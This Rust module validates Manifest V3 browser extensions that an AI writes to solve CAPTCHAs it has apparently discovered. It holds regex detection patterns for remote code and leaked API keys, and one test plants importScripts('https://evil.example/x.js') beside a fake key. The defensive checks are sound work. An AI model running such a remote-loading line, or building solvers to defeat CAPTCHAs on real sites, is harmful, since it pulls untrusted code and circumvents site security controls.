//! Static validation of the extension the discovering AI wrote.
//!
//! The forge never generates the extension itself: the AI that discovered the
//! CAPTCHA designs and writes it in the workspace's `extension/` directory.
//! This module is the gate that keeps a broken package out of the catalogue:
//!
//! * `manifest.json` is a real Manifest V3 document (name, version,
//!   description, background service worker, popup, content scripts, icons);
//! * every file the manifest references exists inside the extension directory
//!   (no absolute paths, `..` segments or URLs);
//! * every declared icon is a valid PNG whose dimensions match its key;
//! * no remote code (`importScripts` of an http(s) URL, remote `<script src>`,
//!   `eval`, `new Function`) and no hard-coded credential material;
//! * the session's slug, version, host patterns, capabilities and secret
//!   fields are valid catalogue values, and the capability required by the
//!   known family is claimed.

use std::path::Path;

use regex::Regex;
use serde_json::{json, Value};

use uc_env::solvers::SolverCapability;

use super::visual::decode_png;
use super::workspace::{
    validate_capabilities, validate_host_patterns, validate_secret_fields, validate_slug,
    validate_version, ForgeSession, ForgeWorkspace,
};

/// Largest number of files a single extension may hold before validation
/// stops walking it, so a runaway directory cannot hang the call.
pub const MAX_EXTENSION_FILES: usize = 5_000;

/// One validation report.
#[derive(Debug, Clone)]
pub struct ValidationReport {
    /// Hard problems that keep the extension out of the catalogue.
    pub problems: Vec<String>,
    /// Advisories that do not block registration.
    pub warnings: Vec<String>,
    /// Files found in the extension directory.
    pub files: Vec<String>,
    /// Parsed manifest, when it parsed.
    pub manifest: Option<Value>,
    /// Per-check results.
    pub checks: Vec<Value>,
}

impl ValidationReport {
    /// Whether no hard problem was found.
    pub fn valid(&self) -> bool {
        self.problems.is_empty()
    }

    /// JSON form stored on the session and returned by the tool.
    pub fn to_json(&self) -> Value {
        json!({
            "valid": self.valid(),
            "problems": self.problems,
            "warnings": self.warnings,
            "files": self.files,
            "manifest": self.manifest,
            "checks": self.checks,
        })
    }
}

struct Checker {
    problems: Vec<String>,
    warnings: Vec<String>,
    checks: Vec<Value>,
}

impl Checker {
    fn new() -> Self {
        Checker {
            problems: Vec::new(),
            warnings: Vec::new(),
            checks: Vec::new(),
        }
    }

    fn pass(&mut self, name: &str, detail: impl Into<String>) {
        self.checks
            .push(json!({"check": name, "ok": true, "detail": detail.into()}));
    }

    fn problem(&mut self, name: &str, detail: impl Into<String>) {
        let detail = detail.into();
        self.checks
            .push(json!({"check": name, "ok": false, "detail": detail}));
        self.problems.push(format!("{name}: {detail}"));
    }

    fn warn(&mut self, detail: impl Into<String>) {
        self.warnings.push(detail.into());
    }
}

/// Recursively collect the extension's files as forward-slash relative paths.
pub fn collect_extension_files(root: &Path) -> Vec<String> {
    let mut files = Vec::new();
    collect_into(root, root, &mut files);
    files.sort();
    files
}

fn collect_into(root: &Path, directory: &Path, files: &mut Vec<String>) {
    if files.len() >= MAX_EXTENSION_FILES {
        return;
    }
    let Ok(entries) = std::fs::read_dir(directory) else {
        return;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        let name = entry.file_name();
        let name = name.to_string_lossy();
        if name.starts_with('.') {
            continue;
        }
        if path.is_dir() {
            if directory == root && matches!(name.as_ref(), "dist" | "node_modules") {
                continue;
            }
            collect_into(root, &path, files);
        } else if path.is_file() {
            if directory == root && matches!(name.as_ref(), "record.json" | "forge.json") {
                continue;
            }
            if let Ok(relative) = path.strip_prefix(root) {
                files.push(relative.to_string_lossy().replace('\\', "/"));
            }
        }
    }
}

/// Whether a manifest path is a plain relative path inside the extension.
pub fn is_safe_relative_path(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.starts_with('/')
        || trimmed.starts_with('\\')
        || trimmed.contains("://")
        || trimmed.contains('\\')
        || trimmed.contains(':')
    {
        return false;
    }
    trimmed
        .split('/')
        .all(|segment| !segment.is_empty() && segment != "." && segment != "..")
}

/// Whether a string is a Chrome match pattern (or `<all_urls>`).
pub fn is_valid_match_pattern(raw: &str) -> bool {
    let pattern = raw.trim();
    if pattern == "<all_urls>" {
        return true;
    }
    let Some((scheme, rest)) = pattern.split_once("://") else {
        return false;
    };
    if !matches!(scheme, "*" | "http" | "https" | "file" | "ftp") {
        return false;
    }
    if scheme == "file" {
        return rest.starts_with('/');
    }
    let Some((host, path)) = rest.split_once('/') else {
        return false;
    };
    if host.is_empty() {
        return false;
    }
    let host_valid = if host == "*" {
        true
    } else {
        let bare = host.strip_prefix("*.").unwrap_or(host);
        !bare.is_empty()
            && bare.len() <= 253
            && bare
                .chars()
                .all(|ch| ch.is_ascii_alphanumeric() || ch == '-' || ch == '.')
            && !bare.starts_with('.')
            && !bare.ends_with('.')
            && !bare.contains("..")
    };
    host_valid && !path.is_empty()
}

fn extension_file_exists(extension_dir: &Path, raw: &str) -> bool {
    is_safe_relative_path(raw) && extension_dir.join(raw.trim()).is_file()
}

fn png_dimensions(extension_dir: &Path, raw: &str) -> Result<(u32, u32), String> {
    let path = extension_dir.join(raw.trim());
    let bytes = std::fs::read(&path).map_err(|error| format!("{}: {error}", path.display()))?;
    let image = decode_png(&bytes).map_err(|error| format!("{raw}: {error}"))?;
    Ok((image.width, image.height))
}

fn scan_source_file(
    checker: &mut Checker,
    extension_dir: &Path,
    relative: &str,
    remote_patterns: &[(&str, Regex)],
    secret_patterns: &[(&str, Regex)],
) {
    let path = extension_dir.join(relative);
    let Ok(content) = std::fs::read_to_string(&path) else {
        return;
    };
    for (name, pattern) in remote_patterns {
        if pattern.is_match(&content) {
            checker.problem(
                "remote_code",
                format!("{relative} matches the remote-code pattern `{name}`; Manifest V3 forbids remote code and eval"),
            );
        }
    }
    for (name, pattern) in secret_patterns {
        if pattern.is_match(&content) {
            checker.problem(
                "hardcoded_secret",
                format!("{relative} contains credential material matching `{name}`; the extension must read operator secrets from storage, never embed them"),
            );
        }
    }
}

/// Validate the extension directory and the session metadata.
pub fn validate_extension(workspace: &ForgeWorkspace, session: &ForgeSession) -> ValidationReport {
    let mut checker = Checker::new();
    let extension_dir = workspace.extension_dir();

    // Session metadata first: it is what the registry record will carry.
    if let Err(error) = validate_slug(&session.slug) {
        checker.problem("session_slug", error.to_string());
    }
    if let Err(error) = validate_version(&session.version) {
        checker.problem("session_version", error.to_string());
    }
    if session.name.trim().is_empty() || session.name.len() > 160 {
        checker.problem(
            "session_name",
            "name must be 1-160 characters so the registry record is valid",
        );
    }
    if let Err(error) = validate_host_patterns(&session.host_patterns) {
        checker.problem("session_host_patterns", error.to_string());
    }
    if session.capabilities.is_empty() {
        checker.problem(
            "session_capabilities",
            "no capability declared; set capabilities (for example image_grid, detection) when triggering or registering",
        );
    } else {
        if let Err(error) = validate_capabilities(&session.capabilities) {
            checker.problem("session_capabilities", error.to_string());
        }
        if session.capabilities.iter().any(|capability| {
            SolverCapability::parse(capability) == Some(SolverCapability::Capture)
        }) {
            checker.problem(
                "session_capabilities",
                "a solver record cannot claim `capture`; that capability belongs to capture extensions",
            );
        }
        if let Some(required) = session
            .canonical_kind
            .as_deref()
            .and_then(uc_captcha::puzzle::required_capability)
        {
            let claimed = session.capabilities.iter().any(|capability| {
                SolverCapability::parse(capability) == SolverCapability::parse(required)
            });
            if !claimed {
                checker.problem(
                    "session_capabilities",
                    format!(
                        "the `{}` family needs the `{required}` capability, which the session does not claim",
                        session.family
                    ),
                );
            }
        }
    }
    if let Err(error) = validate_secret_fields(&session.secret_fields) {
        checker.problem("session_secret_fields", error.to_string());
    }

    // Extension directory and manifest.
    if !extension_dir.is_dir() {
        checker.problem(
            "extension_dir",
            format!(
                "extension directory {} does not exist; write the extension files there",
                extension_dir.display()
            ),
        );
        return ValidationReport {
            problems: checker.problems,
            warnings: checker.warnings,
            files: Vec::new(),
            manifest: None,
            checks: checker.checks,
        };
    }
    let files = collect_extension_files(&extension_dir);
    if files.is_empty() {
        checker.problem(
            "extension_files",
            format!("{} holds no files", extension_dir.display()),
        );
        return ValidationReport {
            problems: checker.problems,
            warnings: checker.warnings,
            files,
            manifest: None,
            checks: checker.checks,
        };
    }
    checker.pass("extension_files", format!("{} file(s)", files.len()));

    let manifest_path = extension_dir.join("manifest.json");
    if !manifest_path.is_file() {
        checker.problem("manifest", "manifest.json is missing");
        return ValidationReport {
            problems: checker.problems,
            warnings: checker.warnings,
            files,
            manifest: None,
            checks: checker.checks,
        };
    }
    let manifest_raw = match std::fs::read_to_string(&manifest_path) {
        Ok(raw) => raw,
        Err(error) => {
            checker.problem("manifest", format!("manifest.json is unreadable: {error}"));
            return ValidationReport {
                problems: checker.problems,
                warnings: checker.warnings,
                files,
                manifest: None,
                checks: checker.checks,
            };
        }
    };
    let manifest: Value = match serde_json::from_str(&manifest_raw) {
        Ok(value) => value,
        Err(error) => {
            checker.problem(
                "manifest",
                format!("manifest.json is not valid JSON: {error}"),
            );
            return ValidationReport {
                problems: checker.problems,
                warnings: checker.warnings,
                files,
                manifest: None,
                checks: checker.checks,
            };
        }
    };
    if !manifest.is_object() {
        checker.problem("manifest", "manifest.json must be a JSON object");
        return ValidationReport {
            problems: checker.problems,
            warnings: checker.warnings,
            files,
            manifest: Some(manifest),
            checks: checker.checks,
        };
    }
    checker.pass("manifest", "manifest.json parses");

    // Manifest V3 basics.
    match manifest.get("manifest_version").and_then(Value::as_u64) {
        Some(3) => checker.pass("manifest_version", "3"),
        Some(other) => checker.problem(
            "manifest_version",
            format!("manifest_version is {other}; the catalogue requires Manifest V3 (3)"),
        ),
        None => checker.problem(
            "manifest_version",
            "manifest_version is missing or not a number",
        ),
    }
    match manifest.get("name").and_then(Value::as_str) {
        Some(name) if !name.trim().is_empty() && name.len() <= 160 => {
            checker.pass("manifest_name", name.to_string())
        }
        Some(name) if name.len() > 160 => checker.problem(
            "manifest_name",
            format!("name is {} characters; keep it to 160 or fewer", name.len()),
        ),
        _ => checker.problem("manifest_name", "name is missing or empty"),
    }
    let manifest_version = manifest.get("version").and_then(Value::as_str);
    let manifest_version_pattern = Regex::new(r"^\d+(?:\.\d+){0,3}$").expect("static regex");
    match manifest_version {
        Some(version) if manifest_version_pattern.is_match(version) => {
            if version != session.version {
                checker.problem(
                    "manifest_version_value",
                    format!(
                        "manifest version {version} differs from the forge session version {}",
                        session.version
                    ),
                );
            } else {
                checker.pass("manifest_version_value", version.to_string());
            }
        }
        Some(version) => checker.problem(
            "manifest_version_value",
            format!("manifest version '{version}' is not 1-4 dot-separated integers"),
        ),
        None => checker.problem("manifest_version_value", "version is missing"),
    }
    match manifest.get("description").and_then(Value::as_str) {
        Some(description) if !description.trim().is_empty() => {
            if description.len() > 132 {
                checker.warn(format!(
                    "manifest description is {} characters; Chrome truncates it at 132",
                    description.len()
                ));
            }
            checker.pass("manifest_description", "present");
        }
        _ => checker.problem("manifest_description", "description is missing or empty"),
    }

    // Permissions.
    if let Some(permissions) = manifest.get("permissions") {
        match permissions.as_array() {
            Some(items) if items.iter().all(Value::is_string) => {
                let broad: Vec<&str> = items
                    .iter()
                    .filter_map(Value::as_str)
                    .filter(|permission| {
                        matches!(
                            *permission,
                            "debugger"
                                | "management"
                                | "nativeMessaging"
                                | "proxy"
                                | "cookies"
                                | "history"
                                | "bookmarks"
                                | "clipboardRead"
                                | "geolocation"
                                | "downloads"
                                | "webRequest"
                                | "webRequestBlocking"
                                | "tabCapture"
                                | "desktopCapture"
                                | "privacy"
                                | "contentSettings"
                                | "browsingData"
                                | "identity"
                                | "power"
                        )
                    })
                    .collect();
                if broad.is_empty() {
                    checker.pass("permissions", format!("{} permission(s)", items.len()));
                } else {
                    checker.warn(format!(
                        "broad permissions declared: {}; keep the minimum the solver needs",
                        broad.join(", ")
                    ));
                    checker.pass(
                        "permissions",
                        format!("{} permission(s) with advisories", items.len()),
                    );
                }
            }
            _ => checker.problem("permissions", "permissions must be an array of strings"),
        }
    }
    if let Some(host_permissions) = manifest.get("host_permissions") {
        match host_permissions.as_array() {
            Some(items) => {
                let invalid: Vec<String> = items
                    .iter()
                    .filter_map(Value::as_str)
                    .filter(|pattern| !is_valid_match_pattern(pattern))
                    .map(str::to_string)
                    .collect();
                if invalid.is_empty() {
                    checker.pass("host_permissions", format!("{} pattern(s)", items.len()));
                } else {
                    checker.problem(
                        "host_permissions",
                        format!("invalid match pattern(s): {}", invalid.join(", ")),
                    );
                }
                let all_urls = items
                    .iter()
                    .filter_map(Value::as_str)
                    .any(|pattern| pattern == "<all_urls>" || pattern == "*://*/*");
                if all_urls && !session.host_patterns.is_empty() {
                    checker.warn(format!(
                        "host_permissions cover every host while the session is scoped to {}; narrow the manifest or clear host_patterns",
                        session.host_patterns.join(", ")
                    ));
                }
            }
            None => checker.problem("host_permissions", "host_permissions must be an array"),
        }
    }

    // Background service worker.
    let service_worker = manifest
        .pointer("/background/service_worker")
        .and_then(Value::as_str);
    match service_worker {
        Some(path) if extension_file_exists(&extension_dir, path) => {
            if !path.ends_with(".js") {
                checker.problem(
                    "background",
                    format!("service_worker {path} is not a .js file"),
                );
            } else {
                checker.pass("background", path.to_string());
            }
        }
        Some(path) => checker.problem(
            "background",
            format!(
                "background.service_worker {path} does not exist inside the extension directory"
            ),
        ),
        None => checker.problem(
            "background",
            "background.service_worker is missing; Manifest V3 solvers need a service worker",
        ),
    }

    // Popup and action icons.
    if let Some(action) = manifest.get("action") {
        if let Some(popup) = action.get("default_popup").and_then(Value::as_str) {
            if extension_file_exists(&extension_dir, popup) && popup.ends_with(".html") {
                checker.pass("popup", popup.to_string());
            } else {
                checker.problem(
                    "popup",
                    format!("action.default_popup {popup} is missing or not an .html file"),
                );
            }
        } else {
            checker.warn(
                "no action.default_popup; operators configure BYOK providers through the popup",
            );
        }
        if let Some(default_icon) = action.get("default_icon") {
            match default_icon {
                Value::String(path) => {
                    if !extension_file_exists(&extension_dir, path) {
                        checker
                            .problem("action_icon", format!("default_icon {path} does not exist"));
                    }
                }
                Value::Object(sizes) => {
                    for (size, path) in sizes {
                        let Some(path) = path.as_str() else {
                            checker.problem(
                                "action_icon",
                                format!("default_icon.{size} is not a path"),
                            );
                            continue;
                        };
                        if !extension_file_exists(&extension_dir, path) {
                            checker.problem(
                                "action_icon",
                                format!("default_icon.{size} -> {path} does not exist"),
                            );
                        }
                    }
                }
                _ => checker.problem("action_icon", "default_icon must be a path or a size map"),
            }
        }
    }

    // Icons: real PNGs whose dimensions match their declared size.
    match manifest.get("icons") {
        Some(Value::Object(icons)) if !icons.is_empty() => {
            let mut ok = true;
            for (size, path) in icons {
                let Some(path) = path.as_str() else {
                    checker.problem("icons", format!("icons.{size} is not a path"));
                    ok = false;
                    continue;
                };
                if !extension_file_exists(&extension_dir, path) {
                    checker.problem("icons", format!("icons.{size} -> {path} does not exist"));
                    ok = false;
                    continue;
                }
                match png_dimensions(&extension_dir, path) {
                    Ok((width, height)) => {
                        if let Ok(declared) = size.parse::<u32>() {
                            if width != declared || height != declared {
                                checker.problem(
                                    "icons",
                                    format!(
                                        "icons.{size} -> {path} is {width}x{height}, not {declared}x{declared}"
                                    ),
                                );
                                ok = false;
                            }
                        }
                    }
                    Err(error) => {
                        checker.problem("icons", format!("icons.{size} -> {error}"));
                        ok = false;
                    }
                }
            }
            if ok {
                checker.pass("icons", format!("{} valid PNG icon(s)", icons.len()));
            }
        }
        Some(_) => checker.problem("icons", "icons must be a non-empty object"),
        None => checker.warn("no icons declared; Chrome uses a generic puzzle icon"),
    }

    // Content scripts.
    match manifest.get("content_scripts").and_then(Value::as_array) {
        Some(scripts) if !scripts.is_empty() => {
            let mut ok = true;
            for (index, script) in scripts.iter().enumerate() {
                let matches = script.get("matches").and_then(Value::as_array);
                match matches {
                    Some(patterns) if !patterns.is_empty() => {
                        for pattern in patterns {
                            let Some(pattern) = pattern.as_str() else {
                                checker.problem(
                                    "content_scripts",
                                    format!("content_scripts[{index}].matches holds a non-string"),
                                );
                                ok = false;
                                continue;
                            };
                            if !is_valid_match_pattern(pattern) {
                                checker.problem(
                                    "content_scripts",
                                    format!("content_scripts[{index}].matches has invalid pattern {pattern}"),
                                );
                                ok = false;
                            }
                        }
                    }
                    _ => {
                        checker.problem(
                            "content_scripts",
                            format!("content_scripts[{index}].matches must be a non-empty array"),
                        );
                        ok = false;
                    }
                }
                let js = script.get("js").and_then(Value::as_array);
                match js {
                    Some(items) if !items.is_empty() => {
                        for item in items {
                            let Some(path) = item.as_str() else {
                                checker.problem(
                                    "content_scripts",
                                    format!("content_scripts[{index}].js holds a non-string"),
                                );
                                ok = false;
                                continue;
                            };
                            if !extension_file_exists(&extension_dir, path) {
                                checker.problem(
                                    "content_scripts",
                                    format!("content_scripts[{index}].js {path} does not exist"),
                                );
                                ok = false;
                            }
                        }
                    }
                    _ => {
                        checker.problem(
                            "content_scripts",
                            format!("content_scripts[{index}].js must be a non-empty array"),
                        );
                        ok = false;
                    }
                }
                if let Some(css) = script.get("css") {
                    if let Some(items) = css.as_array() {
                        for item in items {
                            if let Some(path) = item.as_str() {
                                if !extension_file_exists(&extension_dir, path) {
                                    checker.problem(
                                        "content_scripts",
                                        format!("content_scripts[{index}].css {path} does not exist"),
                                    );
                                    ok = false;
                                }
                            }
                        }
                    } else {
                        checker.problem(
                            "content_scripts",
                            format!("content_scripts[{index}].css must be an array"),
                        );
                        ok = false;
                    }
                }
                if let Some(run_at) = script.get("run_at").and_then(Value::as_str) {
                    if !matches!(run_at, "document_start" | "document_end" | "document_idle") {
                        checker.problem(
                            "content_scripts",
                            format!("content_scripts[{index}].run_at '{run_at}' is not a valid value"),
                        );
                        ok = false;
                    }
                }
                if let Some(all_frames) = script.get("all_frames") {
                    if !all_frames.is_boolean() {
                        checker.problem(
                            "content_scripts",
                            format!("content_scripts[{index}].all_frames must be a boolean"),
                        );
                        ok = false;
                    }
                }
            }
            if ok {
                checker.pass("content_scripts", format!("{} script block(s)", scripts.len()));
            }
        }
        Some(_) => checker.problem("content_scripts", "content_scripts must be a non-empty array"),
        None => checker.problem(
            "content_scripts",
            "content_scripts is missing; a solver extension injects its content script on the challenge hosts",
        ),
    }

    // Web accessible resources.
    if let Some(resources) = manifest.get("web_accessible_resources") {
        match resources.as_array() {
            Some(entries) => {
                for (index, entry) in entries.iter().enumerate() {
                    if let Some(matches) = entry.get("matches").and_then(Value::as_array) {
                        for pattern in matches {
                            if let Some(pattern) = pattern.as_str() {
                                if !is_valid_match_pattern(pattern) {
                                    checker.problem(
                                        "web_accessible_resources",
                                        format!(
                                            "entry {index} has invalid match pattern {pattern}"
                                        ),
                                    );
                                }
                            }
                        }
                    } else {
                        checker.problem(
                            "web_accessible_resources",
                            format!("entry {index} has no matches array"),
                        );
                    }
                    if let Some(items) = entry.get("resources").and_then(Value::as_array) {
                        for item in items {
                            if let Some(path) = item.as_str() {
                                if !path.contains('*')
                                    && !extension_file_exists(&extension_dir, path)
                                {
                                    checker.problem(
                                        "web_accessible_resources",
                                        format!("resource {path} does not exist"),
                                    );
                                }
                            }
                        }
                    }
                }
                checker.pass(
                    "web_accessible_resources",
                    format!("{} entry/entries", entries.len()),
                );
            }
            None => checker.problem("web_accessible_resources", "must be an array"),
        }
    }

    // Content security policy: Manifest V3 forbids remote script and eval.
    if let Some(policy) = manifest.get("content_security_policy") {
        let rendered = policy.to_string().to_ascii_lowercase();
        if rendered.contains("unsafe-eval") {
            checker.problem(
                "content_security_policy",
                "unsafe-eval is forbidden in Manifest V3 and rejected by the Chrome Web Store",
            );
        }
        if rendered.contains("http://") || rendered.contains("https://") {
            checker.problem(
                "content_security_policy",
                "remote script sources are not allowed in the extension CSP",
            );
        }
    }

    // Source scan: remote code and hard-coded credentials.
    let remote_patterns = [
        (
            "importScripts(remote)",
            Regex::new(r#"importScripts\s*\(\s*["']\s*https?://"#).expect("static regex"),
        ),
        (
            "script src(remote)",
            Regex::new(r#"<script[^>]*\bsrc\s*=\s*["']\s*https?://"#).expect("static regex"),
        ),
        ("eval(", Regex::new(r"\beval\s*\(").expect("static regex")),
        (
            "new Function(",
            Regex::new(r"\bnew\s+Function\s*\(").expect("static regex"),
        ),
        (
            "document.write(",
            Regex::new(r"\bdocument\.write\s*\(").expect("static regex"),
        ),
    ];
    let secret_patterns = [
        (
            "openai-style key",
            Regex::new(r"\bsk-[A-Za-z0-9_-]{20,}").expect("static regex"),
        ),
        (
            "google api key",
            Regex::new(r"\bAIza[0-9A-Za-z_-]{30,}").expect("static regex"),
        ),
        (
            "github token",
            Regex::new(r"\bghp_[A-Za-z0-9]{30,}").expect("static regex"),
        ),
        (
            "slack token",
            Regex::new(r"\bxox[baprs]-[A-Za-z0-9-]{10,}").expect("static regex"),
        ),
        (
            "aws access key",
            Regex::new(r"\bAKIA[0-9A-Z]{16}\b").expect("static regex"),
        ),
        (
            "private key block",
            Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").expect("static regex"),
        ),
    ];
    let mut scanned = 0usize;
    for file in &files {
        let lower = file.to_ascii_lowercase();
        if lower.ends_with(".js") || lower.ends_with(".html") || lower.ends_with(".htm") {
            scan_source_file(
                &mut checker,
                &extension_dir,
                file,
                &remote_patterns,
                &secret_patterns,
            );
            scanned += 1;
        }
    }
    checker.pass(
        "source_scan",
        format!("{scanned} script/html file(s) scanned"),
    );

    ValidationReport {
        problems: checker.problems,
        warnings: checker.warnings,
        files,
        manifest: Some(manifest),
        checks: checker.checks,
    }
}

/// Shared fixtures for the forge module tests: a valid session and a
/// complete, valid Manifest V3 extension tree.
#[cfg(test)]
pub(crate) mod tests_support {
    use super::*;
    use crate::tools::extension_forge::workspace::{now_rfc3339, ForgeSession, ForgeWorkspace};

    pub(crate) fn session() -> ForgeSession {
        let at = now_rfc3339();
        ForgeSession {
            schema_version: 1,
            slug: "acme-widget".into(),
            family: "image_grid".into(),
            family_source: "image_grid".into(),
            canonical_kind: Some("image_grid".into()),
            family_known: true,
            name: "Acme Widget".into(),
            version: "1.0.0".into(),
            description: "test".into(),
            host_patterns: vec!["example.com".into()],
            capabilities: vec!["image_grid".into(), "detection".into()],
            secret_fields: vec!["byok_api_key".into()],
            priority: None,
            status: "triggered".into(),
            skill_sha256: "0".repeat(64),
            created_at: at.clone(),
            updated_at: at,
            evidence: None,
            ocr_runs: 0,
            samples: 0,
            trials: 0,
            policies: 0,
            promoted_policy: None,
            validation: None,
            package: None,
            registration: None,
            events: Vec::new(),
        }
    }

    pub(crate) fn png(width: u32, height: u32) -> Vec<u8> {
        super::super::visual::tests::encode_png(
            width,
            height,
            &vec![200u8; (width * height * 4) as usize],
        )
    }

    pub(crate) fn write_valid_extension(workspace: &ForgeWorkspace) {
        let dir = workspace.extension_dir();
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::create_dir_all(dir.join("icons")).unwrap();
        std::fs::write(
            dir.join("manifest.json"),
            serde_json::to_string_pretty(&json!({
                "manifest_version": 3,
                "name": "Acme Widget Solver",
                "version": "1.0.0",
                "description": "Solves the Acme Widget image grid.",
                "permissions": ["storage"],
                "host_permissions": ["https://example.com/*"],
                "background": {"service_worker": "src/background.js"},
                "action": {"default_popup": "src/popup.html", "default_icon": {"16": "icons/icon16.png"}},
                "icons": {"16": "icons/icon16.png", "48": "icons/icon48.png", "128": "icons/icon128.png"},
                "content_scripts": [{
                    "matches": ["https://example.com/*"],
                    "js": ["src/content.js"],
                    "run_at": "document_idle",
                    "all_frames": true
                }]
            }))
            .unwrap(),
        )
        .unwrap();
        std::fs::write(
            dir.join("src/background.js"),
            "chrome.runtime.onInstalled.addListener(() => {});\n",
        )
        .unwrap();
        std::fs::write(
            dir.join("src/content.js"),
            "(() => { const apiKey = null; })();\n",
        )
        .unwrap();
        std::fs::write(
            dir.join("src/popup.html"),
            "<!doctype html><html><body><h1>Acme</h1></body></html>\n",
        )
        .unwrap();
        std::fs::write(dir.join("icons/icon16.png"), png(16, 16)).unwrap();
        std::fs::write(dir.join("icons/icon48.png"), png(48, 48)).unwrap();
        std::fs::write(dir.join("icons/icon128.png"), png(128, 128)).unwrap();
        std::fs::write(dir.join("README.md"), "# Acme Widget Solver\n").unwrap();
    }
}

#[cfg(test)]
mod tests {
    use super::tests_support::{session, write_valid_extension};
    use super::*;
    use crate::tools::extension_forge::workspace::ForgeWorkspace;

    #[test]
    fn a_complete_extension_validates_and_lists_its_files() {
        let dir = tempfile::tempdir().unwrap();
        let workspace = ForgeWorkspace::open(dir.path().join("ws"));
        workspace.create_dirs().unwrap();
        let current = session();
        workspace.save_session(&current).unwrap();
        write_valid_extension(&workspace);
        let report = validate_extension(&workspace, &current);
        assert!(report.valid(), "problems: {:?}", report.problems);
        assert_eq!(report.warnings.len(), 0, "warnings: {:?}", report.warnings);
        assert_eq!(report.files.len(), 8);
        assert!(report.files.contains(&"manifest.json".to_string()));
        assert_eq!(report.manifest.as_ref().unwrap()["manifest_version"], 3);
        let json = report.to_json();
        assert_eq!(json["valid"], true);
    }

    #[test]
    fn manifest_problems_are_reported_precisely() {
        let dir = tempfile::tempdir().unwrap();
        let workspace = ForgeWorkspace::open(dir.path().join("ws"));
        workspace.create_dirs().unwrap();
        let current = session();
        workspace.save_session(&current).unwrap();
        write_valid_extension(&workspace);
        let manifest_path = workspace.extension_dir().join("manifest.json");
        let mut manifest: Value =
            serde_json::from_str(&std::fs::read_to_string(&manifest_path).unwrap()).unwrap();
        manifest["manifest_version"] = json!(2);
        manifest["version"] = json!("2.0.0");
        manifest["background"]["service_worker"] = json!("src/missing.js");
        manifest["icons"]["48"] = json!("icons/icon16.png");
        manifest["content_scripts"][0]["matches"] = json!(["not a pattern"]);
        manifest["host_permissions"] = json!(["https://example.com/*", "bad pattern"]);
        std::fs::write(
            &manifest_path,
            serde_json::to_string_pretty(&manifest).unwrap(),
        )
        .unwrap();
        let report = validate_extension(&workspace, &current);
        assert!(!report.valid());
        let joined = report.problems.join("\n");
        assert!(joined.contains("manifest_version is 2"), "{joined}");
        assert!(
            joined.contains("manifest version 2.0.0 differs"),
            "{joined}"
        );
        assert!(joined.contains("src/missing.js does not exist"), "{joined}");
        assert!(joined.contains("is 16x16, not 48x48"), "{joined}");
        assert!(joined.contains("invalid pattern not a pattern"), "{joined}");
        assert!(
            joined.contains("invalid match pattern(s): bad pattern"),
            "{joined}"
        );
    }

    #[test]
    fn remote_code_and_embedded_credentials_are_rejected() {
        let dir = tempfile::tempdir().unwrap();
        let workspace = ForgeWorkspace::open(dir.path().join("ws"));
        workspace.create_dirs().unwrap();
        let current = session();
        workspace.save_session(&current).unwrap();
        write_valid_extension(&workspace);
        let dir_path = workspace.extension_dir();
        std::fs::write(
            dir_path.join("src/content.js"),
            "importScripts('https://evil.example/x.js');\neval('1+1');\nconst key = 'sk-abcdefghijklmnopqrstuvwxyz123456';\n",
        )
        .unwrap();
        let report = validate_extension(&workspace, &current);
        assert!(!report.valid());
        let joined = report.problems.join("\n");
        assert!(joined.contains("remote_code"), "{joined}");
        assert!(joined.contains("importScripts(remote)"), "{joined}");
        assert!(joined.contains("eval("), "{joined}");
        assert!(joined.contains("hardcoded_secret"), "{joined}");
        assert!(joined.contains("openai-style key"), "{joined}");
        assert!(
            !joined.contains("sk-abcdefghijklmnopqrstuvwxyz123456"),
            "the secret value must not be echoed"
        );
    }

    #[test]
    fn session_metadata_problems_are_reported() {
        let dir = tempfile::tempdir().unwrap();
        let workspace = ForgeWorkspace::open(dir.path().join("ws"));
        workspace.create_dirs().unwrap();
        write_valid_extension(&workspace);
        let mut current = session();
        current.capabilities = vec!["slider".into()];
        current.secret_fields = vec!["password".into()];
        current.host_patterns = vec!["https://example.com".into()];
        workspace.save_session(&current).unwrap();
        let report = validate_extension(&workspace, &current);
        assert!(!report.valid());
        let joined = report.problems.join("\n");
        assert!(
            joined.contains("needs the `image_grid` capability"),
            "{joined}"
        );
        assert!(
            joined.contains("unknown secret field 'password'"),
            "{joined}"
        );
        assert!(joined.contains("bare host suffix"), "{joined}");

        current.capabilities = vec!["capture".into()];
        let report = validate_extension(&workspace, &current);
        assert!(report
            .problems
            .join("\n")
            .contains("cannot claim `capture`"));
    }

    #[test]
    fn a_missing_extension_directory_is_reported() {
        let dir = tempfile::tempdir().unwrap();
        let workspace = ForgeWorkspace::open(dir.path().join("ws"));
        workspace.create_dirs().unwrap();
        let current = session();
        workspace.save_session(&current).unwrap();
        std::fs::remove_dir(workspace.extension_dir()).unwrap();
        let report = validate_extension(&workspace, &current);
        assert!(!report.valid());
        assert!(
            report.problems[0].contains("does not exist"),
            "{:?}",
            report.problems
        );
    }

    #[test]
    fn match_patterns_and_safe_paths_are_checked() {
        assert!(is_valid_match_pattern("<all_urls>"));
        assert!(is_valid_match_pattern("https://example.com/*"));
        assert!(is_valid_match_pattern("*://*.example.com/path/*"));
        assert!(is_valid_match_pattern("file:///*"));
        assert!(!is_valid_match_pattern("https://"));
        assert!(!is_valid_match_pattern("https://example.com"));
        assert!(!is_valid_match_pattern("ftp:/x"));
        assert!(!is_valid_match_pattern("javascript://x/y"));
        assert!(!is_valid_match_pattern("https://exa mple.com/*"));
        assert!(is_safe_relative_path("src/background.js"));
        assert!(!is_safe_relative_path("/etc/passwd"));
        assert!(!is_safe_relative_path("../outside.js"));
        assert!(!is_safe_relative_path("https://example.com/x.js"));
        assert!(!is_safe_relative_path("src\\background.js"));
        assert!(!is_safe_relative_path(""));
    }
}
